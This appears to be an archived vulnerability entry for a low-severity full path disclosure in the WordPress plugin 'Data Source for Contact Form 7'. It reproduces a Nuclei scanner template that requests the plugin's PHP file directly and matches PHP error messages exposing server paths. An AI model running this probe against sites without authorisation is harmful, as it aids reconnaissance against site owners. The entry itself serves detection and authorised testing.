---
title: 'wp-cf7-data-source-fpd: WordPress Data Source for Contact Form 7 - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress Data Source for Contact Form 7
published: '2026-01-24'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-cf7-data-source-fpd.yaml
biupoc_url: https://poc.biu.life/ti/vl2bEOB1OezsVv3mcdmjzOE3suWk6D2zieg4KbMzDgO_piwENMMB2EoCbRyiIX44_3owueUmmuqBdnLqgbjRNvL-bfZl7Y0I-bcOz2cid_nZ4dRc5Ty7kGlZY05FUyUqeAuKcOIy
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-cf7-data-source-fpd.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
- https://cve.imfht.com/poc_detail/4f8b7acf4b1a85a1e8129beaf043fcf9073c9bec
- https://wordpress.org/plugins/cf7-data-source/
- https://cf7-datasource.dwbooster.com/
---

# wp-cf7-data-source-fpd: WordPress Data Source for Contact Form 7 - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vl2bEOB1OezsVv3mcdmjzOE3suWk6D2zieg4KbMzDgO_piwENMMB2EoCbRyiIX44_3owueUmmuqBdnLqgbjRNvL-bfZl7Y0I-bcOz2cid_nZ4dRc5Ty7kGlZY05FUyUqeAuKcOIy) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Data Source for Contact Form 7
- **收录日期**：2026-01-24
- **PoC 状态**：Public

## 描述

WordPress Plugin CData Source for Contact Form 7 files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.

## PoC

```yaml
id: wp-cf7-data-source-fpd

info:
  name: WordPress Data Source for Contact Form 7 - Full Path Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    WordPress Plugin CData Source for Contact Form 7 files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.
  reference:
    - https://wordpress.org/plugins/cf7-data-source/
  metadata:
    verified: true
    max-request: 1
    publicwww-query: "/plugins/cf7-data-source"
  tags: wp,wordpress,wp-plugin,fpd,call-now-button,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/cf7-data-source/cf7-datasource.php"

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "Fatal error", "Uncaught Error") || contains_all(body, "Warning:", "failed to open stream")'
          - 'status_code == 200 || status_code == 500'
          - 'contains(body, "cf7-data-source")'
        condition: and
# digest: 4b0a00483046022100d382aae9b341fc1f8d63992db48939582dc92e3ed5fd81bd3b96be1f177db31b022100f6665bd8f1762a27bba332ed745d7031de846eb280c3813235bf1d0cf5253cc5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-cf7-data-source-fpd-wordpress-data-source-for-contact-form-7-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-cf7-data-source-fpd-wordpress-data-source-for-contact-form-7-full-path-disclosure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-cf7-data-source-fpd.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.8
- https://cve.imfht.com/poc_detail/4f8b7acf4b1a85a1e8129beaf043fcf9073c9bec
- https://wordpress.org/plugins/cf7-data-source/
- https://cf7-datasource.dwbooster.com/
